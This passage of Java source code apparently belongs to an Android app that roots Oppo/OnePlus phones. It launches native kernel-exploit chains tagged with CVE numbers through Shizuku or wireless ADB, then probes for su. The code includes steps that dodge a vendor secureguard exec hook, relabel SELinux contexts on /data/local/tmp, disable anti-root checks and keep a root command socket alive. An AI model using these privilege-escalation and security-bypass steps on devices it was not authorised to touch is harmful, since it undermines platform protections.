                                        new String[]{"PATH=/system/bin:/system/xbin", "HOME=/"}, "/");
                            } catch (Throwable ignored) {}
                        }
                    }, "export-dump");
                    t.setDaemon(true);
                    t.start();
                    try { t.join(EXPORT_WAIT_MS); } catch (InterruptedException ignored) {}
                    String out = holder[0];
                    if (t.isAlive()) {
                        append("[log] 读取日志超时 " + (EXPORT_WAIT_MS / 1000) + "s，改用自动快照");
                    } else if (out != null && !out.contains("__ERR__")) {
                        live = true;
                        String[] parts = out.split("@@FILE ", -1);
                        for (int i = 1; i < parts.length; i++) {
                            int nl = parts[i].indexOf('\n');
                            if (nl <= 0) continue;
                            dump.put(parts[i].substring(0, nl).trim(),
                                    parts[i].substring(nl + 1));
                        }
                    }
                }
                for (String f : RUN_LOG_FILES) {
                    sb.append("===== ").append(f).append(" =====\n");
                    String body = live ? dump.get(f) : null;
                    if (body != null) {
                        sb.append(body);
                        if (!body.endsWith("\n")) sb.append('\n');
                        continue;
                    }
                    String snap = readRunLogSnapshot(f);
                    if (snap != null) {
                        sb.append("(Shizuku 不可用，以下为自动快照)\n").append(snap).append('\n');
                        continue;
                    }
                    sb.append(Shz.ready() ? "(read failed)\n" : "(Shizuku 未运行，且无自动快照)\n");
                }
                sb.append("===== kernel dmesg =====\n")
                        .append(live && dump.containsKey("dmesg")
                                ? dump.get("dmesg")
                                : "(Shizuku 未运行，未读取 dmesg)").append('\n');
                sb.append("===== kernel pstore =====\n")
                        .append(live && dump.containsKey("pstore")
                                ? dump.get("pstore")
                                : "(Shizuku 未运行，未读取 pstore)").append('\n');
                try {
                    java.io.File wl = new java.io.File(getFilesDir(), "wadb.log");
                    if (wl.exists()) {
                        sb.append("===== app files/wadb.log =====\n");
                        java.io.FileInputStream fis = new java.io.FileInputStream(wl);
                        byte[] all = new byte[(int) wl.length()];
                        int n = fis.read(all);
                        fis.close();
                        if (n > 0) sb.append(new String(all, 0, n, "UTF-8")).append('\n');
                    }
                } catch (Throwable ignored) {}
                try {
                    java.io.File uar = new java.io.File(
                            new java.io.File(getFilesDir(), "uar61821"), "run.log");
                    if (uar.exists()) {
                        sb.append("===== app files/uar61821/run.log =====\n");
                        long flen = uar.length();
                        long want = Math.min(flen, 3000000L);
                        java.io.RandomAccessFile raf = new java.io.RandomAccessFile(uar, "r");
                        raf.seek(flen - want);
                        byte[] all = new byte[(int) want];
                        int total = 0;
                        while (total < all.length) {
                            int n = raf.read(all, total, all.length - total);
                            if (n <= 0) break;
                            total += n;
                        }
                        raf.close();
                        if (flen > want) sb.append("...(前面省略 ").append(flen - want).append(" 字节)\n");
                        if (total > 0) sb.append(new String(all, 0, total, "UTF-8")).append('\n');
                    }
                } catch (Throwable ignored) {}
                sb.append("===== app console =====\n").append(log);
                String path = null;
                String name = "oplus-root-" + new java.text.SimpleDateFormat(
                        "yyyyMMdd-HHmmss", java.util.Locale.US).format(new java.util.Date()) + ".txt";
                byte[] payload = sb.toString().getBytes(java.nio.charset.StandardCharsets.UTF_8);
                /* Prefer the shared Download folder so the file shows up in any
                 * file manager; MediaStore is the only way to write there on
                 * Android 11+ without MANAGE_EXTERNAL_STORAGE. */
                try {
                    ContentValues cv = new ContentValues();
                    cv.put(MediaStore.MediaColumns.DISPLAY_NAME, name);
                    cv.put(MediaStore.MediaColumns.MIME_TYPE, "text/plain");
                    cv.put(MediaStore.MediaColumns.RELATIVE_PATH,
                            Environment.DIRECTORY_DOWNLOADS + "/OplusRootLogs");
                    Uri uri = getContentResolver().insert(
                            MediaStore.Downloads.EXTERNAL_CONTENT_URI, cv);
                    if (uri != null) {
                        OutputStream os = getContentResolver().openOutputStream(uri);
                        if (os != null) {
                            os.write(payload);
                            os.close();
                            path = "Download/OplusRootLogs/" + name;
                        }
                    }
                } catch (Throwable t) {
                    append("[log] MediaStore 写入失败: " + t);
                }
                if (path == null) {
                    try {
                        File dir = new File(getExternalFilesDir(null), "logs");
                        if (!dir.exists()) dir.mkdirs();
                        File out = new File(dir, name);
                        FileOutputStream fos = new FileOutputStream(out);
                        fos.write(payload);
                        fos.close();
                        path = out.getAbsolutePath();
                    } catch (Throwable t) {
                        append("[log] 写入失败: " + t);
                    }
                }
                final String p = path;
                ui.post(new Runnable() {
                    @Override public void run() {
                        if (p == null) {
                            toastOnUi("导出失败");
                        } else {
                            append("[log] 已导出: " + p);
                            toastOnUi("日志已导出到 " + p);
                        }
                    }
                });
            }
        }).start();
    }

    private void startRun() {
        if (running) return;
        if (options.isEmpty()) {
            setStatus(CHIP_RED, "内核未匹配");
            append("[-] 当前内核不在支持列表中: " + release);
            return;
        }
        if (selectedOption < 0 || selectedOption >= options.size()) selectedOption = 0;
        final Option sel = options.get(selectedOption);
        if ("cve98432".equals(sel.kind)) {
            startCve98432Test();
            return;
        }
        /* 143204 直接在应用内执行，不看 Shizuku / 无线 ADB 状态。 */
        final boolean noShell = "uar61821".equals(sel.kind) || "uar".equals(sel.kind);
        if (!noShell && !Shz.ready()) {
            setStatus(CHIP_AMBER, "请先授权");
            append("[-] " + Shz.channelName() + " 尚未授权，也未连接无线 ADB。");
            return;
        }
        String bootId = readBootId();
        String lastBoot = prefs.getString("last_boot", "");
        boolean same = !bootId.isEmpty() && bootId.equals(lastBoot);
        if (same && !sameBoot.isChecked()) {
            setStatus(CHIP_RED, "需重启后重试");
            append("[!] 本次开机已经执行过内核漏洞。请先重启手机，避免在已 armed 的内核上重复触发导致黄屏/panic。");
            append("    如已确认风险，可勾选“允许同一开机重复执行”后再试。");
            return;
        }
        final Option opt = options.get(selectedOption);
        if (!opt.available) {
            setStatus(CHIP_RED, "该漏洞未适配当前内核");
            append("[-] " + opt.title + " 在当前内核没有 profile，已阻止执行；请选择另一项可用漏洞。");
            return;
        }
        final String bid = bootId;
        String msg = ("uar61821".equals(opt.kind)
                   ? "143204 按 Shizuku 状态选运行域：已授权走 shell 域，未授权则应用内执行（6.12.69 b1d 两种都支持）。\n请确认：刚重启不久、本开机未执行过其他内核漏洞、已安装 KernelSU 管理器。\n\n"
                   : ("uar".equals(opt.kind) && !Shz.ready()
                      ? "6.12 的 143204 链需部署到 /data/local/tmp，仍需 Shizuku / 无线 ADB 授权；当前未授权，继续会直接中止。\n\n"
                      : "请确认：刚重启不久、本开机未执行过其他内核漏洞、已安装 KernelSU 管理器并通过 Shizuku 授权。\n\n"))
                + "失败可能导致黄屏、重启或内核 panic。若某个漏洞曾黄屏/重启，重启后请改选另一个可用漏洞。";
        final String bodyText = msg;
        showConfirmDialog(opt, bid, bodyText);
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQ_VPN) {
            if (resultCode == RESULT_OK) {
                startVpnTestService();
            } else {
                append("[-] 未授权 VPN，98432 测试未启动");
                finishCve98432Test(false);
            }
        } else if (requestCode == REQ_KP_IMG || requestCode == REQ_KP_JSON) {
            if (resultCode == RESULT_OK && data != null && data.getData() != null) {
                final Uri u = data.getData();
                final boolean isImg = requestCode == REQ_KP_IMG;
                new Thread(new Runnable() {
                    @Override public void run() { doKernelProfileImport(u, isImg); }
                }, "kp-import").start();
            }
        }
    }

    private void startCve98432Test() {
        if (running) return;
        Intent prep = VpnService.prepare(this);
        running = true;
        runBtn.setEnabled(false);
        checkBtn.setEnabled(false);
        permBtn.setEnabled(false);
        runBtn.setAlpha(0.55f);
        busy.setVisibility(View.VISIBLE);
        setStatus(CHIP_AMBER, "98432 测试中…");
        append("[*] 启动 CVE-2026-98432 4.19 TCP UAF 测试（不 root）");
        if (prep != null) {
            try {
                startActivityForResult(prep, REQ_VPN);
            } catch (Throwable t) {
                append("[-] VPN 授权界面启动失败: " + t);
                finishCve98432Test(false);
            }
        } else {
            startVpnTestService();
        }
    }

    private void startVpnTestService() {
        final File logFile = new File(getFilesDir(), "cve98432.log");
        try {
            Intent svc = new Intent(this, Cve98432VpnService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc); else startService(svc);
        } catch (Throwable t) {
            append("[-] 98432 测试服务启动失败: " + t);
            finishCve98432Test(false);
            return;
        }
        new Thread(new Runnable() {
            @Override public void run() {
                long pos = 0;
                boolean sawRunning = false;
                long start = System.currentTimeMillis();
                while (System.currentTimeMillis() - start <
                        (Cve98432VpnService.runSeconds() + 25) * 1000L) {
                    boolean alive = Cve98432VpnService.isRunning();
                    if (alive) sawRunning = true;
                    try {
                        if (logFile.exists()) {
                            RandomAccessFile raf = new RandomAccessFile(logFile, "r");
                            long len = raf.length();
                            if (len > pos) {
                                raf.seek(pos);
                                byte[] buf = new byte[(int) Math.min(4096, len - pos)];
                                int n = raf.read(buf);
                                if (n > 0) {
                                    pos += n;
                                    append(new String(buf, 0, n, "UTF-8").trim());
                                }
                            }
                            raf.close();
                        }
                    } catch (Throwable ignored) {}
                    if (sawRunning && !alive) break;
                    if (!sawRunning && System.currentTimeMillis() - start > 8000L) break;
                    try { Thread.sleep(1000L); } catch (InterruptedException ignored) {}
                }
                if (Cve98432VpnService.isRunning()) {
                    try { stopService(new Intent(MainActivity.this, Cve98432VpnService.class)); } catch (Throwable ignored) {}
                }
                append("[*] 98432 测试结束: " + Cve98432VpnService.statusText());
                finishCve98432Test(Cve98432VpnService.hitCount() > 0);
            }
        }, "cve98432-tail").start();
    }

    private void finishCve98432Test(final boolean hit) {
        ui.post(new Runnable() {
            @Override public void run() {
                running = false;
                runBtn.setEnabled(true);
                checkBtn.setEnabled(true);
                permBtn.setEnabled(true);
                runBtn.setAlpha(1f);
                busy.setVisibility(View.GONE);
                setStatus(hit ? CHIP_GREEN : CHIP_AMBER,
                        hit ? "98432 UAF 命中" : "98432 测试结束");
            }
        });
    }

    /** 与应用同风格的「开始前确认」卡片（替代系统灰底 AlertDialog）。 */
    private void showConfirmDialog(final Option opt, final String bid, String msg) {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setPadding(dp(22), dp(20), dp(22), dp(16));
        box.setBackground(roundedStroke(CARD, 22, CARD_STROKE));

        TextView title = label("开始前确认", 19f, TEXT);
        title.setTypeface(null, android.graphics.Typeface.BOLD);
        box.addView(title);

        TextView ver = label(opt.title, 11.5f, ACCENT);
        ver.setTypeface(null, android.graphics.Typeface.BOLD);
        ver.setPadding(dp(10), dp(4), dp(10), dp(4));
        ver.setBackground(rounded(0xFF173B34, 20));
        LinearLayout.LayoutParams vlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        vlp.topMargin = dp(10);
        box.addView(ver, vlp);

        TextView descView = label(opt.desc, 11f, MUTED);
        LinearLayout.LayoutParams dslp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        dslp.topMargin = dp(6);
        box.addView(descView, dslp);

        TextView body = new TextView(this);
        body.setText(msg);
        body.setTextSize(13.5f);
        body.setTextColor(0xFFD6E6F5);
        body.setLineSpacing(dp(4), 1.05f);
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        blp.topMargin = dp(12);
        box.addView(body, blp);

        View div = new View(this);
        div.setBackgroundColor(0xFF1E3A52);
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(1));
        dlp.topMargin = dp(16);
        dlp.bottomMargin = dp(14);
        box.addView(div, dlp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        TextView cancel = dialogButton("取消", MUTED, 0xFF163047, false);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        clp.rightMargin = dp(10);
        row.addView(cancel, clp);
        TextView go = dialogButton("继续提权", 0xFF04201C, ACCENT, true);
        row.addView(go, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1.4f));
        box.addView(row);

        final AlertDialog dlg = new AlertDialog.Builder(this).setView(box).create();
        cancel.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { dlg.dismiss(); }
        });
        go.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                dlg.dismiss();
                beginRun(opt, bid);
            }
        });
        dlg.show();
        try {
            Window w = dlg.getWindow();
            if (w != null) {
                w.setBackgroundDrawable(new android.graphics.drawable.ColorDrawable(
                        android.graphics.Color.TRANSPARENT));
                WindowManager.LayoutParams lp = new WindowManager.LayoutParams();
                lp.copyFrom(w.getAttributes());
                lp.width = (int) (getResources().getDisplayMetrics().widthPixels * 0.92f);
                lp.height = WindowManager.LayoutParams.WRAP_CONTENT;
                w.setAttributes(lp);
            }
        } catch (Throwable ignored) {}
    }

    /** /data/local/tmp 可写性 + SELinux 上下文预检（无线 ADB / Shizuku 的 shell 身份）。 */
    private String preflightTmp(String[] baseEnv) {
        String cmd = "echo '[pf] id: '$(id 2>&1); "
                + "echo '[pf] tmp: '$(ls -ldZ /data/local/tmp 2>&1); "
                + "echo \"[pf] env: bc=${#BOOTCLASSPATH} dx=${#DEX2OATBOOTCLASSPATH} ssc=${#SYSTEMSERVERCLASSPATH} sj=${#STANDALONE_SYSTEMSERVER_JARS} art=${#ANDROID_ART_ROOT} i18n=${#ANDROID_I18N_ROOT} tz=${#ANDROID_TZDATA_ROOT} root=${#ANDROID_ROOT} data=${#ANDROID_DATA} st=${#ANDROID_STORAGE} asec=${#ASEC_MOUNTPOINT} ext=${#EXTERNAL_STORAGE}\"; "
                + "if touch /data/local/tmp/.oplusroot_pf_$$ 2>&1; then "
                + "echo '[pf] touch=ok'; rm -f /data/local/tmp/.oplusroot_pf_$$; "
                + "else echo '[pf] touch=fail'; "
                + "for c in \"chcon u:object_r:shell_data_file:s0 /data/local/tmp\" "
                + "\"toybox chcon u:object_r:shell_data_file:s0 /data/local/tmp\" "
                + "\"restorecon /data/local/tmp\" "
                + "\"setfattr -n security.selinux -v u:object_r:shell_data_file:s0 /data/local/tmp\"; do "
                + "echo \"[pf] try: $c\"; $c 2>&1; done; "
                + "if touch /data/local/tmp/.oplusroot_pf_$$ 2>&1; then "
                + "echo '[pf] fix=ok'; rm -f /data/local/tmp/.oplusroot_pf_$$; "
                + "else echo '[pf] fix=fail（需 root: restorecon /data/local/tmp）'; fi; fi";
        String out = Shz.exec(new String[]{"/system/bin/sh", "-c", cmd}, baseEnv, "/");
        if (out == null) out = "";
        return out.replace("__EXIT__0", "").trim();
    }

    private void beginRun(final Option opt, final String bootId) {
        if (running) return;
        running = true;
        runBtn.setEnabled(false);
        checkBtn.setEnabled(false);
        permBtn.setEnabled(false);
        runBtn.setAlpha(0.55f);
        busy.setVisibility(View.VISIBLE);
        setStatus(CHIP_AMBER, "正在提权…");
        new Thread(new Runnable() {
            @Override public void run() {
                boolean ok = false;
                boolean marked = false;
                try {
                    String nativeDir = getApplicationInfo().nativeLibraryDir;
                    String filesDir = getFilesDir().getAbsolutePath();
                    final boolean allowShellOn = prefs.getBoolean("allow_shell", true);
                    java.util.ArrayList<String> beList = new java.util.ArrayList<String>();
                    beList.add("PATH=/system/bin:/system/xbin:/data/adb/ksu/bin");
                    beList.add("HOME=/");
                    beList.add("ALLOW_SHELL=" + (allowShellOn ? "--allow-shell" : ""));
                    if (release.contains("g9f3e0d04f8d6"))
                        beList.add("CVE98260_WD=1");   /* PYS110: 加独立看门狗进程 */
                    String[] baseEnv = beList.toArray(new String[0]);
                    append("[*] allow_shell: "
                            + (allowShellOn ? "开（提权后 shell 自动获得 root）" : "关"));
                    boolean installed = false;
                    try {
                        getPackageManager().getPackageInfo(managerPkg, 0);
                        installed = true;
                    } catch (Throwable ignored) {}
                    if (!installed && Shz.ready()) {
                        String pm = Shz.exec(new String[]{"/system/bin/sh", "-c",
                                "pm path " + managerPkg}, baseEnv, "/");
                        installed = pm.contains("package:");
                    }
                    if (!installed) {
                        append("[-] 未安装所选管理器: " + managerLabel + " (" + managerPkg + ")");
                        return;
                    }

                    prefs.edit()
                            .putString("last_boot", bootId)
                            .putString("last_exploit", opt.id)
                            .putString("last_result", "started")
                            .apply();
                    marked = true;

                    if (Shz.ready()) {
                        try { append(preflightTmp(baseEnv)); } catch (Throwable ignored) {}
                    }

                    final boolean appCtx = "uar61821".equals(opt.kind);
                    if ("uar".equals(opt.kind) && !Shz.ready()) {
                        append("[!] 6.12 的 143204 链需部署到 /data/local/tmp，仍需 Shizuku / 无线 ADB 授权。");
                        return;
                    }
                    String chainOut = "";
                    if ("uhidroot".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 99491 标定链…");
                        chainOut = runUhidroot(baseEnv, opt.lib);
                        append(chainOut);
                    } else if ("timer".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 Timer 引擎，最长等待 360 秒…");
                        chainOut = runTimer(baseEnv);
                        append(chainOut);
                    } else if ("timerpf".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 Timer capfirst 引擎，最长等待 300 秒…");
                        chainOut = runTimerCapfirst(baseEnv, opt);
                        append(chainOut);
                    } else if ("juzi".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 97935 引擎，最长等待 300 秒…");
                        chainOut = runJuzi97935(baseEnv, opt);
                        append(chainOut);
                    } else if ("cve99235".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 99491 slide + 99235 实验链，最长等待 660 秒…");
                        chainOut = runCve99235(baseEnv, opt);
                        append(chainOut);
                    } else if ("cve99235_515".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 5.15 99235 实验链，最长等待 240 秒…");
                        chainOut = runCve99235_515(baseEnv, opt);
                        append(chainOut);
                    } else if ("ghostlock".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 " + opt.title + " 引擎，最长等待 360 秒…");
                        chainOut = runGhostlock(baseEnv, opt);
                        append(chainOut);
                    } else if ("baka".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 CVE-2026-43499 · BakaSU-PostLock（pfum10c48），最长等待 360 秒…");
                        chainOut = runBakaSU(baseEnv, opt);
                        append(chainOut);
                    } else if ("uar".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 CVE-2026-143204 实验链，最长等待 360 秒…");
                        chainOut = runUar(baseEnv, opt.arg);
                        append(chainOut);
                    } else if ("uar61821".equals(opt.kind)) {
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 开始执行 CVE-2026-143204 (6.18 UMH) 实验链，最长等待 840 秒…");
                        chainOut = runUar61821(baseEnv, opt.arg);
                        append(chainOut);
                    } else {
                        List<String> env = new ArrayList<String>();
                        env.add("PATH=/system/bin:/system/xbin:/data/adb/ksu/bin");
                        env.add("HOME=/");
                        env.add("ALLOW_SHELL=" + (allowShellOn ? "--allow-shell" : ""));
                        env.add("PYB110_DIR=" + nativeDir);
                        env.add("PYB110_MANAGER=" + managerName);
                        env.add("PYB110_MANAGER_PKG=" + managerPkg);
                        env.add("PYB110_LATE_LOAD=1");
                        env.add("PYB110_UNLOAD_GUARD=1");
                        env.add("PYB110_GATE=0");
                        env.add("PYB110_SOFT_REBOOT=0");
                        env.add("PYB110_DISABLE_ANTIROOT=1");
                        env.add("PYB110_SUSFS=0");
                        env.add("PYB110_VFS=0");
                        env.add("PYB110_UNIVERSAL=0");
                        env.add("PYB110_UNIVERSAL_KSUD=" + nativeDir + "/libksud_universal.so");
                        env.add("PYB110_FILES_DIR=" + filesDir);
                        env.add("PYB110_SUSFS_KO=" + nativeDir + "/libsusfs_guard_lkm_612.so");
                        env.add("PYB110_VFS_KO=" + nativeDir + "/libhybridmount.so");
                        env.add("IC_LOG_PATH=/data/local/tmp/shark_ic.log");
                        if ("yes".equals(opt.payload)) {
                            env.add("PAYLOAD_CMD=sh /data/local/tmp/ksu_stage.sh " + managerPkg);
                        }
                        List<String> cmd = new ArrayList<String>();
                        String sharkDir = nativeDir;
                        String sharkPty = nativeDir + "/libptytee.so";
                        if ("libkozchain.so".equals(opt.lib)) {
                            /* MTK secureguard 的 execveat 钩子对 /data/app 前缀：
                             * uid!=0 上报（安全警告 + 重启）、uid==0 拦截。kozchain
                             * 也要从 /data/local/tmp 跑，且先建好它写 koa.ko /
                             * koa_boot 的 workdir。 */
                            Shz.exec(new String[]{"/system/bin/sh", "-c",
                                    "mkdir -p /data/local/tmp/cve99491"}, baseEnv, "/");
                            if (hasSecureguardExecHook(baseEnv)) {
                                String dst = "/data/local/tmp/" + opt.lib;
                                Shz.exec(new String[]{"/system/bin/sh", "-c",
                                        "cp '" + nativeDir + "/" + opt.lib + "' " + dst
                                                + " && cp '" + nativeDir
                                                + "/libptytee.so' /data/local/tmp/libptytee.so"
                                                + " && chmod 755 " + dst
                                                + " /data/local/tmp/libptytee.so"}, baseEnv, "/");
                                append("[*] 检测到 secureguard exec 钩子 → kozchain 改到 /data/local/tmp 运行");
                                sharkDir = "/data/local/tmp";
                                sharkPty = "/data/local/tmp/libptytee.so";
                            }
                        }
                        cmd.add(sharkDir + "/" + opt.lib);
                        if (opt.arg != null && opt.arg.length() > 0) cmd.add(opt.arg);
                        append("[*] 漏洞: " + opt.title + (opt.desc.length() == 0 ? "" : " · " + opt.desc));
                        append("[*] 内核: " + release);
                        append("[*] 引擎: " + opt.lib + " " + opt.arg);
                        append("[*] 开始执行，请保持 App 在前台…");
                        {
                            /* 用 libptytee.so 给引擎一个 pty（stdio 行缓冲，每行
                             * 立刻落盘到 shark_last.log），但**后台启动**、用
                             * setsid 脱离当前 ADB shell —— 无线调试的连接会在中途
                             * 被系统断掉（日志里 120s 处 EOFException），引擎若攥
                             * 在这条长连接里就跟着一起死。启动后 App 用短连接
                             * 轮询日志，连接断了重连后还能接着读。 */
                            String logPath = "/data/local/tmp/shark_last.log";
                            StringBuilder sh = new StringBuilder();
                            sh.append("rm -f ").append(logPath).append("; cd ")
                              .append('\'').append(sharkDir).append('\'')
                              .append(" && setsid '").append(sharkPty)
                              .append("' '").append(logPath).append('\'');
                            for (String c : cmd) {
                                sh.append(' ').append('\'')
                                  .append(c.replace("'", "'\\''")).append('\'');
                            }
                            sh.append(" </dev/null >/dev/null 2>&1 & sleep 1; echo SHARK_STARTED");
                            final String[] penv = env.toArray(new String[0]);
                            String launchOut = Shz.exec(new String[]{"/system/bin/sh", "-c", sh.toString()},
                                    penv, nativeDir);
                            append("[*] 引擎已后台启动: " + launchOut.replace("__EXIT__0", "").trim());

                            StringBuilder cbuf = new StringBuilder();
                            int waited = 0;
                            boolean finished = false;
                            for (int i = 0; i < 240 && !finished; i++) {
                                Thread.sleep(2000);
                                waited += 2;
                                String all = Shz.exec(new String[]{"/system/bin/sh", "-c",
                                        "cat " + logPath + " 2>/dev/null"}, penv, "/");
                                if (all != null && !all.contains("__ERR__")) {
                                    int cut = all.lastIndexOf("__EXIT__");
                                    if (cut >= 0) all = all.substring(0, cut);
                                    String prev = cbuf.toString();
                                    if (all.startsWith(prev)) {
                                        String delta = all.substring(prev.length());
                                        if (delta.length() > 0) { cbuf.append(delta); append(delta); }
                                    } else if (all.length() > 0) {
                                        cbuf = new StringBuilder(all);
                                        append(all);
                                    }
                                    String full = cbuf.toString();
                                    /* "DONE" 必须整行匹配：cph2841 的日志中间
                                     * 有 PLANT_AGENT_DONE，用 contains("DONE")
                                     * 会在模块刚加载完就提前收工，su 还没就绪就
                                     * 去检测（2.28 是等引擎整个跑完的）。 */
                                    boolean sawDone = false;
                                    for (String line : full.replace("\r", "").split("\n")) {
                                        if (line.trim().equals("DONE")) { sawDone = true; break; }
                                    }
                                    finished = sawDone
                                            || full.contains("PLANT_FAIL")
                                            || full.contains("LATE_LOAD_FAIL")
                                            || full.contains("TEMPROOT_TIMEOUT")
                                            || full.contains("fake chain complete")
                                            || full.contains("SU_WAIT_TIMEOUT")
                                            /* 模块已经加载 / 管理器可用就算成功，
                                             * 不再等引擎跑完内嵌脚本的收尾等待。 */
                                            || full.contains("KSU_LOADED")
                                            || full.contains("kernelsu module resident");
                                }
                                if (i > 0 && i % 15 == 0 && !finished) {
                                    append("[*] 引擎仍在执行，已等待 " + waited + " 秒…");
                                }
                            }
                            chainOut = cbuf.toString();
                            if (!finished) append("[!] 引擎在 480 秒内没有结束标记。");
                        }
                    }

                    if (chainOut.contains("already ran a fire run")) {
                        append("[!] 引擎拒绝了本次触发：本开机已经执行过一次（armed 状态不会复位），必须重启手机再试。");
                        append("    （不是链路失败，重启后重新点即可；同一开机重复触发还可能 panic。）");
                    }
                    String suCmd = "for su in /system/bin/su /data/local/tmp/su /debug_ramdisk/su "
                            + "/data/adb/ksu/bin/su /data/adb/sevenk/bin/su /data/adb/ksud; do "
                            + "if [ -x \"$su\" ]; then echo \"using $su\"; "
                            + "\"$su\" -c id 2>&1 || \"$su\" -c id; exit 0; fi; done; "
                            + "o=$(/system/bin/su -c id 2>&1); "
                            + "case \"$o\" in *uid=0*) "
                            + "echo \"using /system/bin/su (sucompat)\"; "
                            + "echo \"$o\"; exit 0;; esac; "
                            + "echo \"sucompat probe: $(echo \"$o\" | head -n 1)\"; "
                            + "echo NO_SU_BINARY; command -v su || true";
                    /*
                     * The module can be live while userspace su is still
                     * missing (late-load does not install it).  The late-load
                     * script leaves a note saying the App should bring up the
                     * manager and wait for su, so do that here instead of
                     * reporting failure right away.
                     */
                    boolean moduleLive = chainOut.contains("KSU_LOADED")
                            || chainOut.contains("loaded rc=0")
                            || chainOut.contains("[+] ksu ready")
                            || chainOut.contains("modules=1")
                            || chainOut.contains("ladder ok=1")
                            || chainOut.contains("UMH_RESULT_LIVE=1")
                            || chainOut.contains("RESULT=KSU_LIVE")
                            || chainOut.contains("module Live after")
                            || chainOut.contains("[ksu] module live")
                            || chainOut.contains("MODULE_LOADED")
                            || chainOut.contains("kernelsu_live=true")
                            || chainOut.contains("@@EV verify done")
                            || chainOut.contains("ksu: done uid=")
                            || chainOut.contains("installer process finished ok=1")
                            || chainOut.contains("embedded ksud daemon started")
                            || chainOut.contains("self root ok;");
                    String id;
                    if (!allowShellOn) {
                        /* 关闭 allow_shell 后 shell(uid 2000) 不再自动获得 root，
                         * 不能用 su 检测判定成功；以模块 live 标记为准。 */
                        id = moduleLive ? "uid=0(root) module-only" : "NO_SU_BINARY";
                        if (moduleLive)
                            append("[*] 已关闭 allow_shell，跳过 shell su 检测。");
                    } else if (appCtx && !Shz.ready()) {
                        /* 应用内直接跑，没有 shell 可用：按引擎/助手输出判定。 */
                        id = moduleLive ? "uid=0(root) app-context" : "NO_SU_BINARY";
                    } else {
                        id = Shz.exec(new String[]{"/system/bin/sh", "-c", suCmd},
                                baseEnv, "/");
                    }
                    boolean managerOpened = false;
                    if (!id.contains("uid=0") && moduleLive) {
                        append("[*] 模块已加载，正在拉起管理器以生成 su…");
                        try {
                            final Intent mi = getPackageManager()
                                    .getLaunchIntentForPackage(managerPkg);
                            if (mi != null) {
                                mi.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                                ui.post(new Runnable() {
                                    @Override public void run() { startActivity(mi); }
                                });
                                managerOpened = true;
                            } else {
                                append("[!] Java 侧看不到管理器启动入口，尝试 Shizuku shell 启动");
                                managerOpened = launchManagerByShell(managerPkg, baseEnv);
                                if (!managerOpened)
                                    append("[!] 无法找到管理器启动入口");
                            }
                        } catch (Throwable t) {
                            append("[!] 拉起管理器失败: " + t);
                            if (!managerOpened) {
                                managerOpened = launchManagerByShell(managerPkg, baseEnv);
                                if (!managerOpened)
                                    append("[!] 无法找到管理器启动入口");
                            }
                        }
                        for (int i = 0; i < 30 && !id.contains("uid=0") && Shz.ready(); i++) {
                            Thread.sleep(2000);
                            id = Shz.exec(new String[]{"/system/bin/sh", "-c", suCmd},
                                    baseEnv, "/");
                            if (i == 0 || id.contains("uid=0")) {
                                append("[*] 等待 su… " + ((i + 1) * 2) + "s");
                            }
                        }
                    }
                    append("[*] su 检测:\n" + id);
                    boolean timerVerify = chainOut.contains("ROOT_SHELL_OK");
                    if (timerVerify)
                        append("[*] Timer capfirst 验证 shell: ROOT_SHELL_OK（一次性 uid=0 根 shell，u:r:shell:s0）");
                    if (timerVerify) {
                        /* capfirst 阶段 uid=0 之后会 fork 一个 rootd（unix socket
                         * /data/local/tmp/rootd.sock）：即使 stage 2（ksu2）挂了，
                         * 这一轮开机也还有一条 root 命令通道。用同一个二进制当客户端。 */
                        try {
                            String rd = Shz.exec(new String[]{"/system/bin/sh", "-c",
